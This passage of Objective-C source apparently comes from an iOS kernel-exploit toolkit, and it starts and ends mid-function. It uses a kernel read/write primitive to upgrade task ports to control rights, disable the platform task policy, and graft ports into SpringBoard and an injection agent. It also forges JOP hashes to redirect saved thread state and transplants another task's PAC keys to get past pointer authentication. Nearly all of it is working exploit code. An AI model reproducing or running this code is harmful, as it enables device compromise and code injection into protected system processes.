    if (!validGuard) {
        operationError = RCError(118,
            @"DEFAULT message was not the injected SpringBoard guard");
        goto cleanup;
    }

    postWakeRestored = RCDuoWorkerIOTRORestore(io, &operationError);
    if (!postWakeRestored) goto cleanup;
    guardFieldsPatched = NO;
    RCLog(logger,
        @"RC DUO TASK_PORT handler_retained=1 scope=EXC_GUARD thread_ro_untouched=1");

    // The thread descriptor delivered to an unprivileged exception server is
    // an inspect/read right on this build, so thread_suspend() cannot hold it.
    // Keep the agent parked by leaving this exception unanswered instead.
    // Upgrade the independently delivered task descriptor, perform the graft,
    // and send the one reply only after the registered port is in place.
    acquiredTask = message.task.name;
    message.task.name = MACH_PORT_NULL;
    if (!RCUpgradeTaskPortToControl(
            selfTask, targetTask, acquiredTask, &taskPortWordAddress,
            &originalTaskPortWord, &taskPortUpgraded, logger,
            &operationError)) goto cleanup;
    if (!RCDisablePlatformTaskPolicy(
            info.kernelSlide, &policyWordAddress,
            &originalPolicyWord, &taskPolicyBypassed, logger,
            &operationError)) goto cleanup;
    if (!RCLogTaskMapAccessSnapshot(
            selfTask, targetTask, logger, &operationError)) goto cleanup;
    if (!RCValidateSpringBoardTaskPort(
            acquiredTask, targetPID, requireRemoteMemory, logger,
            &operationError)) goto cleanup;
    if (taskPolicyBypassed) {
        if (!RCWrite64(policyWordAddress, originalPolicyWord,
                       &operationError, @"platform task policy restore") ||
            !RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                                @"platform-task-policy-restore")) {
            goto cleanup;
        }
        taskPolicyBypassed = NO;
        RCLog(logger,
            @"RC DUO TASK_PORT policy_restore restored=1 address=0x%016llx original=0x%016llx",
            policyWordAddress, originalPolicyWord);
    }
    if (MACH_PORT_VALID(registeredPort)) {
        kern_return_t registerKR = mach_ports_register(
            acquiredTask, &registeredPort, 1);
        RCLog(logger,
            @"RC DVT GRAFT mach_ports_register=0x%x agent_pid=%d agent_task=0x%x checkin_port=0x%x parked=exception",
            registerKR, targetPID, acquiredTask, registeredPort);
        if (registerKR != KERN_SUCCESS) {
            operationError = RCError(132, [NSString stringWithFormat:
                @"agent check-in port registration failed: 0x%x",
                registerKR]);
            goto cleanup;
        }
        registeredPortGrafted = YES;
    }
    if (!RCReplyDefaultException(&message, KERN_SUCCESS, &operationError,
                                 @"target task-port graft commit")) {
        goto cleanup;
    }
    messageReplied = YES;
    RCLog(logger,
        @"RC DVT GRAFT exception_commit=0x0 agent_pid=%d parked=0",
        targetPID);
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError,
                   @"task-port post-reply guard restore") ||
        !RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                            @"task-port-post-reply-guard")) {
        goto cleanup;
    }
    guardPatched = NO;
    if (!RCRetainExceptionPort(exceptionPort)) {
        operationError = RCError(131,
            @"retained exception-port capacity changed during acquisition");
        goto cleanup;
    }
    exceptionPort = MACH_PORT_NULL;
    actionsMayBeInstalled = NO;
    verified = YES;
    if (taskPort) *taskPort = acquiredTask;
    acquiredTask = MACH_PORT_NULL;
    success = YES;
    // Commit the type upgrade for the lifetime of the returned send right.
    // The receive right and signed ip_kobject were never changed.
    taskPortUpgraded = NO;
    RCLog(logger,
        @"RC DUO TASK_PORT result=PASS pid=%d task_port=0x%x handler_retained=1 fields_restored=1 quarantined=0",
        targetPID, taskPort ? *taskPort : MACH_PORT_NULL);

cleanup:
    if (io && io->readSessionActive) {
        NSError *sessionError = nil;
        if (!RCDuoWorkerIOReadSessionEnd(io, &sessionError) &&
            !operationError) {
            operationError = sessionError;
        }
    }
    if (io->postWakeScriptSequence && !postWakeRestored) {
        NSError *restoreError = nil;
        if (RCDuoWorkerIOTRORestore(io, &restoreError)) {
            postWakeRestored = YES;
            guardPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    // On a failed graft, remove the disposable agent's registered port while
    // its upgraded task right is still usable.  A one-entry null set clears
    // the slot that this transaction installed.
    if (!success && registeredPortGrafted &&
        MACH_PORT_VALID(acquiredTask)) {
        mach_port_t emptyRegisteredPort = MACH_PORT_NULL;
        kern_return_t resetKR = mach_ports_register(
            acquiredTask, &emptyRegisteredPort, 1);
        RCLog(logger,
            @"RC DVT GRAFT cleanup_ports_register=0x%x agent_pid=%d",
            resetKR, targetPID);
        if (resetKR == KERN_SUCCESS) {
            registeredPortGrafted = NO;
        } else if (!operationError) {
            operationError = RCError(133, [NSString stringWithFormat:
                @"agent check-in port rollback failed: 0x%x", resetKR]);
        }
    }

    // Clear the temporary per-thread action before rolling the acquired task
    // descriptor back to inspect/read.  The delivered thread descriptor is
    // not a control right, but task_threads() through acquiredTask is.
    if (actionsMayBeInstalled && messageReceived &&
        MACH_PORT_VALID(message.thread.name)) {
        kern_return_t clearKR = thread_set_exception_ports(
            message.thread.name, masks, MACH_PORT_NULL,
            EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES,
            THREAD_STATE_NONE);
        mach_port_t clearTask = MACH_PORT_VALID(acquiredTask) ?
            acquiredTask : message.task.name;
        if (clearKR != KERN_SUCCESS && MACH_PORT_VALID(clearTask)) {
            clearKR = RCClearThreadHandlerThroughTask(
                clearTask, targetCtid, masks, logger);
        }
        if (clearKR == KERN_SUCCESS) {
            handlerCleared = YES;
            actionsMayBeInstalled = NO;
        }
    }
    if (messageReceived && !messageReplied) {
        NSError *replyError = nil;
        if (RCReplyDefaultException(&message, KERN_SUCCESS, &replyError,
                                    @"SpringBoard task-port cleanup resume")) {
            messageReplied = YES;
        } else if (!operationError) {
            operationError = replyError;
        }
    }

    // The original guard policy may make an in-flight guard fatal.  Restore
    // it only after the exception reply has released the target thread.
    if ((guardPatched || guardFieldsPatched) && io->fd >= 0 &&
        (!messageReceived || messageReplied)) {
        BOOL restored = YES;
        if (guardFieldsPatched) {
            restored = RCWrite64(machInfoAddress, restoreMachInfo, NULL,
                                 @"task-port cleanup mach info") &&
                RCWrite64(codeAddress, restoreCode, NULL,
                          @"task-port cleanup code") && restored;
        }
        if (guardPatched) {
            restored = RCWrite64(guardWordAddress, originalGuardWord, NULL,
                                 @"task-port cleanup guard") && restored;
        }
        if (restored && RCQuiesceTransport(
                kRCDuoHelperTransportTimeoutMs, logger, NULL, @"task-port-cleanup-fields")) {
            guardPatched = NO;
            guardFieldsPatched = NO;
        }
    }
    if (taskPolicyBypassed && policyWordAddress && io->fd >= 0) {
        NSError *restoreError = nil;
        BOOL restored = RCWrite64(
            policyWordAddress, originalPolicyWord, &restoreError,
            @"platform task policy rollback") &&
            RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &restoreError,
                               @"platform-task-policy-rollback");
        RCLog(logger,
            @"RC DUO TASK_PORT policy_rollback restored=%d address=0x%016llx original=0x%016llx",
            restored, policyWordAddress, originalPolicyWord);
        if (restored) {
            taskPolicyBypassed = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    if (taskPortUpgraded && taskPortWordAddress && io->fd >= 0) {
        NSError *restoreError = nil;
        BOOL restored = RCWrite64(
            taskPortWordAddress, originalTaskPortWord, &restoreError,
            @"task-port type rollback") &&
            RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &restoreError,
                               @"task-port-type-rollback");
        RCLog(logger,
            @"RC DUO TASK_PORT type_rollback restored=%d address=0x%016llx original=0x%016llx",
            restored, taskPortWordAddress, originalTaskPortWord);
        if (restored) {
            taskPortUpgraded = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    BOOL quarantined = !dummyMutexSafe || guardPatched ||
        guardFieldsPatched || io->postWakeScriptSequence ||
        taskPortUpgraded || taskPolicyBypassed ||
        (!success && registeredPortGrafted) ||
        (actionsMayBeInstalled && !handlerCleared) ||
        (messageReceived && !messageReplied);
    if (quarantined) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
            @"RC DUO TASK_PORT quarantined=1 mutex_safe=%d fields=%d post_wake=%u handler=%d replied=%d reboot_required=1",
            dummyMutexSafe, guardPatched || guardFieldsPatched,
            io->postWakeScriptSequence, handlerCleared, messageReplied);
        if (error) *error = operationError ?: RCError(120,
            @"task-port acquisition could not be safely unwound");
        return NO;
    }
    RCReleaseDefaultExceptionRights(&message);
    if (MACH_PORT_VALID(acquiredTask))
        mach_port_deallocate(mach_task_self(), acquiredTask);
    if (MACH_PORT_VALID(dummyMach) &&
        RCDuoUnhideDummy(dummyThread, logger)) {
        thread_terminate(dummyMach);
        mach_port_deallocate(mach_task_self(), dummyMach);
    }
    if (MACH_PORT_VALID(exceptionPort)) RCDestroyPort(exceptionPort);
    if (attached) krw_duo_detach_worker_io();
    if (!success) {
        RCLog(logger,
            @"RC DUO TASK_PORT result=FAIL verified=%d helper_released=%d error=%@",
            verified, helperReleased,
            operationError.localizedDescription ?: @"unknown");
        if (error) *error = operationError ?: RCError(121,
            @"SpringBoard task-port acquisition failed");
    }
    return success;
}

BOOL krw_duo_acquire_springboard_task_port(
    RCDuoWorkerIO *io, const _Atomic BOOL *expired, pid_t targetPID,
    mach_port_t *taskPort, krw_log_block_t logger, NSError **error) {
    return RCAcquireTargetTaskPort(
        io, expired, targetPID, "SpringBoard", MACH_PORT_NULL,
        taskPort, YES, logger, error);
}

BOOL krw_duo_acquire_springboard_task_port_for_platform_helper(
    RCDuoWorkerIO *io, const _Atomic BOOL *expired, pid_t targetPID,
    mach_port_t *taskPort, krw_log_block_t logger, NSError **error) {
    return RCAcquireTargetTaskPort(
        io, expired, targetPID, "SpringBoard", MACH_PORT_NULL,
        taskPort, NO, logger, error);
}

BOOL krw_duo_prepare_remote_injection_agent(
    RCDuoWorkerIO *io, const _Atomic BOOL *expired, pid_t agentPID,
    mach_port_t checkinPort, mach_port_t *taskPort,
    krw_log_block_t logger, NSError **error) {
    if (!MACH_PORT_VALID(checkinPort)) {
        if (taskPort) *taskPort = MACH_PORT_NULL;
        if (error) *error = RCError(134,
            @"RemoteInjectionAgent graft requires a valid DTX check-in port");
        return NO;
    }
    return RCAcquireTargetTaskPort(
        io, expired, agentPID, "RemoteInjectionA", checkinPort,
        taskPort, NO, logger, error);
}

typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
} RCDuoOwnedSavedStateContext;

__attribute__((naked, noinline))
static void RCDuoOwnedSavedStateTrap(void) {
    __asm__ volatile(
        "mov x9, #0x401\n"
        "ldr x9, [x9]\n"
        "brk #0\n");
}

__attribute__((noinline, noreturn))
static void RCDuoOwnedSavedStateLanding(void *rawContext) {
    RCDuoOwnedSavedStateContext *context = rawContext;
    atomic_store_explicit(&context->phase, 3, memory_order_release);
    pthread_exit(NULL);
    __builtin_unreachable();
}

static void *RCDuoOwnedSavedStateThread(void *rawContext) {
    RCDuoOwnedSavedStateContext *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    while (atomic_load_explicit(&context->phase,
                                memory_order_acquire) < 2) {
        __asm__ volatile("yield");
    }
    RCDuoOwnedSavedStateTrap();
    atomic_store_explicit(&context->phase, -1, memory_order_release);
    return NULL;
}

BOOL krw_duo_owned_saved_state_probe(RCDuoWorkerIO *io,
                                     const _Atomic BOOL *expired,
                                     krw_log_block_t logger,
                                     NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(97,
            @"owned saved-state proof requires exact Duo KRW");
        return NO;
    }
    gRCDuoWorkerIOQuarantined = NO;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoOwnedSavedStateContext context = {0};
    RCDuoDefaultExceptionMessage message = {0};
    RCDuoThreadState originalState = {0};
    RCDuoSavedStateHead savedHead = {0};
    RCDuoSavedStateTail savedTail = {0};
    RCDuoPACSigner jopSigner;
    RCInitializePACSigner(&jopSigner);
    uint64_t selfProc = 0, selfTask = 0, kernelThread = 0;
    uint64_t savedStateAddress = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t savedX16 = 0, savedX17 = 0, savedJOPHash = 0;
    uint64_t computedOriginalHash = 0, computedRedirectedHash = 0;
    pthread_t pthread = NULL;
    mach_port_t targetMach = MACH_PORT_NULL;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    BOOL attached = NO, messageReceived = NO, replied = NO;
    BOOL writeIssued = NO, quiesced = NO, landed = NO;
    BOOL stateMatched = NO;

    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    if (!RCDuoWorkerIOConnect(io, expired, &operationError) ||
        !krw_duo_attach_worker_io(io, &operationError)) goto cleanup;
    attached = YES;
    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    int createResult = pthread_create(&pthread, NULL,
        RCDuoOwnedSavedStateThread, &context);
    if (createResult != 0 || !pthread) {
        operationError = RCError(98, [NSString stringWithFormat:
            @"owned saved-state pthread_create failed: %d", createResult]);
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 500 &&
         atomic_load_explicit(&context.phase, memory_order_acquire) < 1;
         ++tick) usleep(10000);
    targetMach = (mach_port_t)atomic_load_explicit(
        &context.threadPort, memory_order_acquire);
    if (!MACH_PORT_VALID(targetMach) ||
        !RCResolvePortKobject(selfTask, targetMach, &kernelThread,
                              &operationError) ||
        !RCRead64(kernelThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"owned saved-state ROP key") ||
        !RCRead64(kernelThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"owned saved-state JOP key") ||
        !RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &jopSigner, &operationError)) goto cleanup;
    kern_return_t kr = thread_set_exception_ports(
        targetMach, EXC_MASK_BAD_ACCESS, exceptionPort,
        EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(99, [NSString stringWithFormat:
            @"owned DEFAULT exception install failed: 0x%x", kr]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SAVED_STATE prepared=1 thread=0x%016llx behavior=DEFAULT",
        kernelThread);
    atomic_store_explicit(&context.phase, 2, memory_order_release);
    if (!RCWaitDefaultException(exceptionPort, &message, 5000,
                                &operationError,
                                @"owned saved-state trap")) goto cleanup;
    messageReceived = YES;
    BOOL validTrap = message.exception == EXC_BAD_ACCESS &&
        message.codeCount >= 2 && message.code[1] == UINT64_C(0x401);
    if (!validTrap) {
        operationError = RCError(100, [NSString stringWithFormat:
            @"owned trap mismatch exception=%u code0=0x%016llx code1=0x%016llx",
            message.exception,
            message.codeCount ? message.code[0] : 0,
            message.codeCount >= 2 ? message.code[1] : 0]);
        goto cleanup;
    }
    mach_msg_type_number_t stateCount = ARM_THREAD_STATE64_COUNT;
    kr = thread_get_state(message.thread.name, ARM_THREAD_STATE64,
        (thread_state_t)&originalState, &stateCount);
    if (kr != KERN_SUCCESS || stateCount != ARM_THREAD_STATE64_COUNT) {
        operationError = RCError(101, [NSString stringWithFormat:
            @"owned trapped thread_get_state failed: 0x%x count=%u",
            kr, stateCount]);
        goto cleanup;
    }
    if (!RCReadSavedStateSparse(kernelThread, &savedStateAddress,
                                &savedHead, &savedTail,
                                &operationError,
                                @"owned ARM_SAVED_STATE64")) {
        goto cleanup;
    }
    if (!RCRead64(savedStateAddress +
                      offsetof(RCDuoSavedState64, x[16]),
                  &savedX16, &operationError,
                  @"owned ARM_SAVED_STATE64 x16") ||
        !RCRead64(savedStateAddress +
                      offsetof(RCDuoSavedState64, x[17]),
                  &savedX17, &operationError,
                  @"owned ARM_SAVED_STATE64 x17") ||
        !RCRead64(savedStateAddress +
                      offsetof(RCDuoSavedState64, jophash),
                  &savedJOPHash, &operationError,
                  @"owned ARM_SAVED_STATE64 jophash")) {
        goto cleanup;
    }
    stateMatched = RCSparseSavedStateMatchesThreadState(
        &savedHead, &savedTail, &originalState);
    if (!stateMatched) {
        RCLog(logger,
            @"RC DUO SAVED_STATE sparse_mismatch saved_x0=0x%016llx mach_x0=0x%016llx saved_x28=0x%016llx mach_x28=0x%016llx saved_fp=0x%016llx mach_fp=0x%016llx saved_lr=0x%016llx mach_lr=0x%016llx saved_sp=0x%016llx mach_sp=0x%016llx saved_pc=0x%016llx mach_pc=0x%016llx saved_cpsr=0x%08x mach_cpsr=0x%08x",
            savedHead.x0, originalState.x[0],
            savedTail.x28, originalState.x[28],
            savedTail.fp, originalState.fp,
            savedTail.lr, originalState.lr,
            savedTail.sp, originalState.sp,
            savedTail.pc, originalState.pc,
            savedTail.cpsr, originalState.cpsr);
        operationError = RCError(102,
            @"owned internal saved state did not match Mach thread state");
        goto cleanup;
    }
    RCDuoThreadState redirectedState = originalState;
    arm_thread_state64_t signedState = {0};
    memcpy(&signedState, &redirectedState, sizeof(redirectedState));
    void (*landingFptr)(void) =
        (void (*)(void))RCDuoOwnedSavedStateLanding;
    arm_thread_state64_set_pc_fptr(signedState, landingFptr);
    memcpy(&redirectedState, &signedState, sizeof(redirectedState));
    redirectedState.x[0] = (uint64_t)(uintptr_t)&context;
    uint64_t redirectedPC = redirectedState.pc & kDuoUserVAMask;
    RCDuoJOPHashInputs originalHashInputs = {
        .savedState = savedStateAddress,
        .pc = savedTail.pc,
        .cpsr = savedTail.cpsr,
        .lr = savedTail.lr,
        .x16 = savedX16,
        .x17 = savedX17,
    };
    RCDuoJOPHashInputs redirectedHashInputs = originalHashInputs;
    redirectedHashInputs.pc = redirectedPC;
    uint64_t signedCanaryFirst = 0, signedCanarySecond = 0;
    if (!RCComputePACAndJOPHashes(
            &jopSigner,
            UINT64_C(0x401), UINT64_C(0x7481000000000000),
            UINT64_C(0x501), UINT64_C(0x77d3000000000000),
            &originalHashInputs, &redirectedHashInputs,
            &signedCanaryFirst, &signedCanarySecond,
            &computedOriginalHash, &computedRedirectedHash,
            &operationError)) goto cleanup;
    BOOL hashMatched = computedOriginalHash == savedJOPHash;
    RCLog(logger,
        @"RC DUO SAVED_STATE hash_preflight=%d saved=0x%016llx computed=0x%016llx redirected=0x%016llx state=0x%016llx pc=0x%016llx lr=0x%016llx x16=0x%016llx x17=0x%016llx",
        hashMatched, savedJOPHash, computedOriginalHash,
        computedRedirectedHash, savedStateAddress, savedTail.pc,
        savedTail.lr, savedX16, savedX17);
    if (!hashMatched) {
        operationError = RCError(108,
            @"cooperative PACGA oracle did not reproduce the kernel JOP hash");
        goto cleanup;
    }
    writeIssued = YES;
    if (!RCWriteSavedStateWord(
            savedStateAddress + offsetof(RCDuoSavedState64, x[0]),
            redirectedState.x[0], &operationError,
            @"owned ARM_SAVED_STATE64 x0 redirect") ||
        !RCWriteSavedStateWord(
            savedStateAddress + offsetof(RCDuoSavedState64, pc),
            redirectedPC, &operationError,
            @"owned ARM_SAVED_STATE64 pc redirect") ||
        !RCWriteSavedStateWord(
            savedStateAddress + offsetof(RCDuoSavedState64, jophash),
            computedRedirectedHash, &operationError,
            @"owned ARM_SAVED_STATE64 jophash redirect") ||
        !RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                            @"owned-saved-state")) goto cleanup;
    quiesced = YES;
    RCLog(logger,
        @"RC DUO SAVED_STATE patched=1 address=0x%016llx pc=0x%016llx x0=0x%016llx jophash=0x%016llx",
        savedStateAddress, redirectedPC, redirectedState.x[0],
        computedRedirectedHash);
    if (!RCReplyDefaultException(&message, KERN_SUCCESS, &operationError,
                                 @"owned saved-state resume")) goto cleanup;
    replied = YES;
    RCReleaseDefaultExceptionRights(&message);
    for (unsigned tick = 0; tick < 500; ++tick) {
        if (atomic_load_explicit(&context.phase,
                                 memory_order_acquire) == 3) {
            landed = YES;
            break;
        }
        usleep(10000);
    }
    if (!landed) operationError = RCError(103,
        @"owned saved-state redirect did not reach its landing function");

cleanup:
    if (writeIssued && !quiesced) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
            @"RC DUO SAVED_STATE quarantined=1 reason=write-not-quiesced reboot_required=1");
        if (error) *error = operationError ?: RCError(104,
            @"saved-state write could not be quiesced");
        return NO;
    }
    if (messageReceived && !replied && MACH_PORT_VALID(targetMach))
        thread_terminate(targetMach);
    RCReleaseDefaultExceptionRights(&message);
    if (landed && pthread) pthread_join(pthread, NULL);
    else if (MACH_PORT_VALID(targetMach)) thread_terminate(targetMach);
    if (MACH_PORT_VALID(jopSigner.thread) || jopSigner.cooperativeCreated)
        RCDestroyPACSigner(&jopSigner);
    if (attached) krw_duo_detach_worker_io();
    if (MACH_PORT_VALID(targetMach))
        mach_port_deallocate(mach_task_self(), targetMach);
    if (MACH_PORT_VALID(exceptionPort)) RCDestroyPort(exceptionPort);
    RCLog(logger,
        @"RC DUO SAVED_STATE pass=%d trapped=%d matched=%d quiesced=%d landed=%d",
        landed && quiesced, messageReceived,
        stateMatched, quiesced, landed);
    if (!(landed && quiesced) && error)
        *error = operationError ?: RCError(105,
            @"owned saved-state proof did not complete");
    return landed && quiesced;
}

static BOOL RCPrepareCooperativePACSigner(uint64_t selfTask,
                                          uint64_t ropKey, uint64_t jopKey,
                                          RCDuoPACSigner *signer,
                                          NSError **error);
static BOOL RCExecuteCooperativePACSigner(RCDuoPACSigner *signer,
                                           uint64_t first,
                                           uint64_t firstModifier,
                                           uint64_t second,
                                           uint64_t secondModifier,
                                           uint64_t *signedFirst,
                                           uint64_t *signedSecond,
                                           NSError **error);
static BOOL RCExecuteCooperativePACSignerWithJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error);

// BEGIN cooperative signer stop
/* Phases of the cooperative signer thread. It lives as long as the session, so
 * between requests it has to sleep: spinning used a whole core until iOS killed
 * the app in the background for it (over 80% for 60 seconds), and an app killed
 * with kernel access open restarts the phone. */
enum {
    RCDuoCoopReady = 1,
    RCDuoCoopRun = 2,
    RCDuoCoopDone = 3,
    RCDuoCoopStop = 4,
    RCDuoCoopStopped = 5,
    RCDuoCoopPark = 6,
    RCDuoCoopParked = 7,
};

/*
 * Sleeps without leaving the thread's own code: a bare thread_switch, for the
 * reason given below. A request waits for its answer in steps of 10 ms, so a
 * slice shorter than that costs it nothing.
 */
enum { RCDuoCoopIdleMs = 4 };
__attribute__((always_inline))
static inline void RCDuoCoopSleep(uint64_t milliseconds) {
    register uint64_t x0 __asm__("x0") = 0;
    register uint64_t x1 __asm__("x1") = 2;     /* SWITCH_OPTION_WAIT */
    register uint64_t x2 __asm__("x2") = milliseconds;
    register int64_t x16 __asm__("x16") = -61;  /* thread_switch */
    __asm__ volatile("svc #0x80"
        : "+r"(x0), "+r"(x1), "+r"(x2), "+r"(x16)
        : : "x17", "cc", "memory");
}

/*
 * Called by the signer thread while it waits. The thread runs with another
 * task's PAC keys: it can't return into frames signed with its own, nor call
 * through authenticated pointers. So both ends are bare system calls.
 * bsdthread_terminate is how a pthread ends itself; its stack stays allocated,
 * as it did with thread_terminate.
 */
__attribute__((always_inline))
static inline void RCDuoCoopCheckStop(RCDuoCoopPACContext *context) {
    const int phase = atomic_load_explicit(&context->phase,
                                           memory_order_acquire);
    if (phase == RCDuoCoopStop) {
        /* The owner may free context as soon as it sees this. */
        atomic_store_explicit(&context->phase, RCDuoCoopStopped,
                              memory_order_release);
        for (;;) {
            register uint64_t x0 __asm__("x0") = 0;
            register uint64_t x1 __asm__("x1") = 0;
            register uint64_t x2 __asm__("x2") = 0;
            register uint64_t x3 __asm__("x3") = 0;
            register uint64_t x16 __asm__("x16") = 361; /* bsdthread_terminate */
            __asm__ volatile("svc #0x80"
                : "+r"(x0), "+r"(x1), "+r"(x2), "+r"(x3), "+r"(x16)
                : : "x17", "cc", "memory");
        }
    }
    if (phase == RCDuoCoopPark) {
        atomic_store_explicit(&context->phase, RCDuoCoopParked,
                              memory_order_release);
        for (;;) RCDuoCoopSleep(10000);
    }
}

/* Asks the signer thread to stop or to sleep; NO if it didn't answer in time. */
static BOOL RCDuoCoopRequest(RCDuoCoopPACContext *context, int request,
                             int answer) {
    if (!context) return NO;
    for (unsigned tick = 0; tick < 500; ++tick) {
        int phase = atomic_load_explicit(&context->phase,
                                         memory_order_acquire);
        if (phase == answer) return YES;
        /* A request being signed ends in Done first. */
        if (phase == RCDuoCoopReady || phase == RCDuoCoopDone)
            atomic_compare_exchange_strong_explicit(&context->phase, &phase,
                request, memory_order_acq_rel, memory_order_acquire);
        usleep(1000);
    }
    return NO;
}
// END cooperative signer stop

/* For a signer whose kernel thread must stay allocated: keep it, but asleep. */
static void RCDuoParkPACSigner(RCDuoPACSigner *signer, krw_log_block_t logger) {
    if (!signer->cooperativeCreated) return;
    const BOOL parked = RCDuoCoopRequest(signer->cooperative, RCDuoCoopPark,
                                         RCDuoCoopParked);
    RCLog(logger, @"RC DUO CLEANUP pac_signer_parked=%d", parked);
}

static void RCInitializePACSigner(RCDuoPACSigner *signer) {
    memset(signer, 0, sizeof(*signer));
    signer->thread = MACH_PORT_NULL;
    signer->exceptionPort = MACH_PORT_NULL;
}

static void RCDestroyPACSigner(RCDuoPACSigner *signer) {
    if (MACH_PORT_VALID(signer->thread)) {
        const BOOL stopped = signer->cooperativeCreated &&
            RCDuoCoopRequest(signer->cooperative, RCDuoCoopStop,
                             RCDuoCoopStopped);
        kern_return_t kr = stopped ? KERN_SUCCESS :
            thread_terminate(signer->thread);
        if (signer->cooperativeCreated && !stopped)
            printf("RC DUO PAC cleanup stopped=0 thread_terminate=0x%x\n", kr);
        if (kr != KERN_SUCCESS) {
            fprintf(stderr,
                "RC DUO PAC cleanup quarantined=1 thread_terminate=0x%x\n",
                kr);
            return;
        }
        mach_port_deallocate(mach_task_self(), signer->thread);
    } else if (signer->cooperativeCreated) {
        fprintf(stderr,
            "RC DUO PAC cleanup quarantined=1 unpublished_thread=1\n");
        return;
    }
    RCDestroyPort(signer->exceptionPort);
    free(signer->stack);
    free(signer->cooperative);
    RCInitializePACSigner(signer);
}

/*
 * Prepare a fresh one-shot signer while the target is still running.  The
 * expensive kernel reads, PAC-key transplant, and key readbacks must all
 * happen before SpringBoard is parked.  TH_IN_MACH_EXCEPTION deliberately
 * remains set on the suspended helper so the one post-trap thread_set_state
 * call is Mach-only; RCExecutePACSigner restores the original option before
 * the helper is resumed.
 */
static BOOL RCPreparePACSigner(uint64_t selfTask,
                               uint64_t ropKey, uint64_t jopKey,
                               RCDuoPACSigner *signer, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    RCInitializePACSigner(signer);
    if (![NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-pac-signer-suspended-legacy"])
        return RCPrepareCooperativePACSigner(
            selfTask, ropKey, jopKey, signer, error);
    kern_return_t kr = thread_create(mach_task_self(), &signer->thread);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(34, @"PAC helper thread_create failed");
        return NO;
    }
    if (!RCResolvePortKobject(selfTask, signer->thread,
                              &signer->kernelThread, error)) {
        return NO;
    }
    signer->exceptionPort = RCCreateExceptionPort(error);
    if (!MACH_PORT_VALID(signer->exceptionPort)) return NO;
    kr = thread_set_exception_ports(signer->thread, EXC_MASK_BAD_ACCESS,
        signer->exceptionPort,
        EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(35,
            @"PAC helper thread_set_exception_ports failed");
        return NO;
    }
    signer->stack = calloc(1, 0x4000);
    if (!signer->stack) {
        if (error) *error = RCError(36, @"PAC helper stack allocation failed");
        return NO;
    }
    if ((ropKey | jopKey) == 0) {
        if (error) *error = RCError(56, @"target PAC keys were both zero");
        return NO;
    }
    if (!RCRead64(signer->kernelThread + o->thread_options,
                  &signer->originalOptions, error,
                  @"PAC helper original options") ||
        !RCWrite64(signer->kernelThread + o->thread_options,
                   signer->originalOptions | RCThreadInMachException, error,
                   @"PAC helper TH_IN_MACH_EXCEPTION")) {
        return NO;
    }
    signer->optionsMarked = YES;
    if (!RCWrite64(signer->kernelThread + o->thread_rop_pid, ropKey, error,
                   @"PAC helper ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_jop_pid, jopKey, error,
                   @"PAC helper JOP key")) return NO;
    uint64_t verifiedRopKey = 0;
    uint64_t verifiedJopKey = 0;
    if (!RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &verifiedRopKey, error,
                  @"PAC helper ROP key readback") ||
        !RCRead64(signer->kernelThread + o->thread_jop_pid,
                  &verifiedJopKey, error,
                  @"PAC helper JOP key readback") ||
        verifiedRopKey != ropKey || verifiedJopKey != jopKey) {
        if (error && !*error) *error = RCError(57,
            @"PAC helper key readback did not match the target task");
        return NO;
    }
    return YES;
}

static BOOL RCExecutePACSigner(RCDuoPACSigner *signer,
                               uint64_t first, uint64_t firstModifier,
                               uint64_t second, uint64_t secondModifier,
                               uint64_t *signedFirst, uint64_t *signedSecond,
                               NSError **error) {
    if (signer->cooperative)
        return RCExecuteCooperativePACSigner(
            signer, first, firstModifier, second, secondModifier,
            signedFirst, signedSecond, error);
    if (!MACH_PORT_VALID(signer->thread) ||
        !MACH_PORT_VALID(signer->exceptionPort) || !signer->stack ||
        !signer->kernelThread || !signer->optionsMarked) {
